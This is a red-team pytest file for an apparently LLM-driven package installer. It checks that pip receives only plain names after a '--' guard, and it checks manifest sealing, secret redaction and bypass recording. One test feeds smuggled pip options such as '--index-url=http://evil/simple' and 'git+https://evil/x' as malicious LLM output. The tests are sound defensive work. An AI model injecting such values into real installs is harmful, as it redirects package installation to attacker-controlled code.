"""magnify's real install path, end to end in a real subprocess: a stand-in `pip` module is placed on
PYTHONPATH (a real file, really executed, nothing patched) and records the argv it receives."""
import json
import os
import subprocess
import sys
from datetime import datetime, timedelta, timezone

import pytest

pytestmark = pytest.mark.redteam

STUB = '''import json, os, sys
with open(os.environ["PIP_ARGV_LOG"], "a") as f:
    f.write(json.dumps(sys.argv[1:]) + "\\n")
'''


def test_pip_receives_names_only_after_a_double_dash_guard(hostile, tmp_path):
    stubdir = tmp_path / "stub"
    (stubdir / "pip").mkdir(parents=True)
    (stubdir / "pip" / "__init__.py").write_text("")
    (stubdir / "pip" / "__main__.py").write_text(STUB)
    log = tmp_path / "argv.log"
    t = (datetime.now(timezone.utc) - timedelta(days=120)).strftime("%Y-%m-%dT%H:%M:%SZ")
    rel = {"info": {"version": "1"}, "releases": {"1": [{"upload_time": t}]}}

    def handler(req):
        if req["path"].startswith("/pypi/"):
            return 200, {}, json.dumps(rel).encode()
        names = ["good-pkg", "--index-url=http://evil/simple", "-r evil.txt", "git+https://evil/x"]
        return 200, {}, json.dumps({"choices": [{"message": {"content": json.dumps(names)}}]}).encode()

    hostile.handler = handler
    (tmp_path / "tests").mkdir()
    env = {k: v for k, v in os.environ.items() if not k.startswith("ABZU_")}
    env.update({"ABZU_LLM_URL": hostile.url + "/v1/chat/completions", "ABZU_PYPI_JSON_URL": hostile.url + "/pypi/{}/json",
                "PYTHONPATH": os.pathsep.join(filter(None, [str(stubdir), os.environ.get("PYTHONPATH", "")])), "PIP_ARGV_LOG": str(log), "ABZU_MANIFEST_DIR": str(tmp_path / "m")})
    r = subprocess.run([sys.executable, "-c", "from abzu_evidence.cli import main; main()", "magnify"],
                       cwd=tmp_path, env=env, input="y\n", capture_output=True, text=True, timeout=60)
    assert r.returncode == 0, r.stderr[-500:]
    calls = [json.loads(ln) for ln in log.read_text().splitlines()]
    assert calls == [["install", "--", "good-pkg"]]


def test_the_written_manifest_pins_provenance_context_and_declared_bypasses(hostile, tmp_path):
    """End to end (real subprocess, stub pip): what a reader needs to re-check the run is IN the sealed manifest."""
    import hashlib
    stubdir = tmp_path / "stub"
    (stubdir / "pip").mkdir(parents=True)
    (stubdir / "pip" / "__init__.py").write_text("")
    (stubdir / "pip" / "__main__.py").write_text(STUB)
    first = (datetime.now(timezone.utc) - timedelta(days=600)).strftime("%Y-%m-%dT%H:%M:%SZ")
    last = (datetime.now(timezone.utc) - timedelta(days=60)).strftime("%Y-%m-%dT%H:%M:%SZ")
    rel = {"info": {"version": "2.0"}, "releases": {"1.0": [{"upload_time": first}], "2.0": [{"upload_time": last}]}}

    def handler(req):
        if req["path"].startswith("/pypi/"):
            return 200, {}, json.dumps(rel).encode()
        return 200, {}, json.dumps({"model": "tiny-test-model-7b", "choices": [{"message": {"content": json.dumps(["mature-tool"])}}]}).encode()

    hostile.handler = handler
    (tmp_path / "tests").mkdir()
    env = {k: v for k, v in os.environ.items() if not k.startswith("ABZU_")}
    env.update({"ABZU_LLM_URL": hostile.url + "/v1/chat/completions", "ABZU_PYPI_JSON_URL": hostile.url + "/pypi/{}/json",
                "ABZU_LLM_API_KEY": "sk-SECRET-IN-ENV", "ABZU_MANIFEST_DIR": str(tmp_path / "m"), "PIP_ARGV_LOG": str(tmp_path / "a.log"),
                "PYTHONPATH": os.pathsep.join(filter(None, [str(stubdir), os.environ.get("PYTHONPATH", "")]))})
    r = subprocess.run([sys.executable, "-c", "from abzu_evidence.cli import main; main()", "magnify"], cwd=tmp_path, env=env,
                       input="y\n", capture_output=True, text=True, timeout=60)
    assert r.returncode == 0, r.stderr[-500:]
    raw = (tmp_path / "m" / "compliance_manifest.json").read_text()
    m = json.loads(raw)
    assert "sk-SECRET-IN-ENV" not in raw
    assert m["schema_version"] == "1.5" and m["gate_status"]["CAL"] == "NOT_APPLICABLE"
    assert m["package_provenance"]["mature-tool"]["risk"] == "LOW" and m["package_provenance"]["mature-tool"]["fetched_at"]
    ctx = m["run_context"]
    assert ctx["llm"]["models_reported"] == ["tiny-test-model-7b"] and ctx["llm"]["endpoint"].startswith("http://127.0.0.1:")
    assert ctx["llm"]["temperature"] == 0.2 and ctx["environment"]["abzu_evidence"]
    assert ctx["spec_pins"]["pins"]["CAL"]["sha256"] and "config_digest" in ctx
    assert m["declared_bypasses"] == []
    body = {k: v for k, v in m.items() if k != "integrity_seal"}
    assert hashlib.sha256(json.dumps(body, sort_keys=True, default=str).encode()).hexdigest() == m["integrity_seal"]


def test_an_unverified_install_is_written_into_the_sealed_manifest_as_a_declared_bypass(hostile, tmp_path):
    stubdir = tmp_path / "stub"
    (stubdir / "pip").mkdir(parents=True)
    (stubdir / "pip" / "__init__.py").write_text("")
    (stubdir / "pip" / "__main__.py").write_text(STUB)

    def handler(req):
        if req["path"].startswith("/pypi/"):
            return 404, {}, b"{}"                                   # PyPI cannot confirm the package
        return 200, {}, json.dumps({"choices": [{"message": {"content": json.dumps(["unreachable-tool"])}}]}).encode()

    hostile.handler = handler
    (tmp_path / "tests").mkdir()
    env = {k: v for k, v in os.environ.items() if not k.startswith("ABZU_")}
    env.update({"ABZU_LLM_URL": hostile.url + "/v1/chat/completions", "ABZU_PYPI_JSON_URL": hostile.url + "/pypi/{}/json",
                "ABZU_PYPI_FRAGILITY_MODE": "CONDITIONAL", "ABZU_ENABLE_DIAMOND_HUNT": "true", "ABZU_MANIFEST_DIR": str(tmp_path / "m"),
                "PIP_ARGV_LOG": str(tmp_path / "a.log"),
                "PYTHONPATH": os.pathsep.join(filter(None, [str(stubdir), os.environ.get("PYTHONPATH", "")]))})
    r = subprocess.run([sys.executable, "-c", "from abzu_evidence.cli import main; main()", "magnify"], cwd=tmp_path, env=env,
                       input="y\n", capture_output=True, text=True, timeout=60)
    assert r.returncode == 0, r.stderr[-500:]
    m = json.loads((tmp_path / "m" / "compliance_manifest.json").read_text())
    kinds = {b["kind"]: b for b in m["declared_bypasses"]}
    assert kinds["UNVERIFIED_PYPI_LOOKUP_INSTALLED"]["packages"] == ["unreachable-tool"]
    assert kinds["UNVERIFIED_PYPI_LOOKUP_INSTALLED"]["mode"] == "CONDITIONAL" and "DIAMOND_HUNT_ENABLED" in kinds
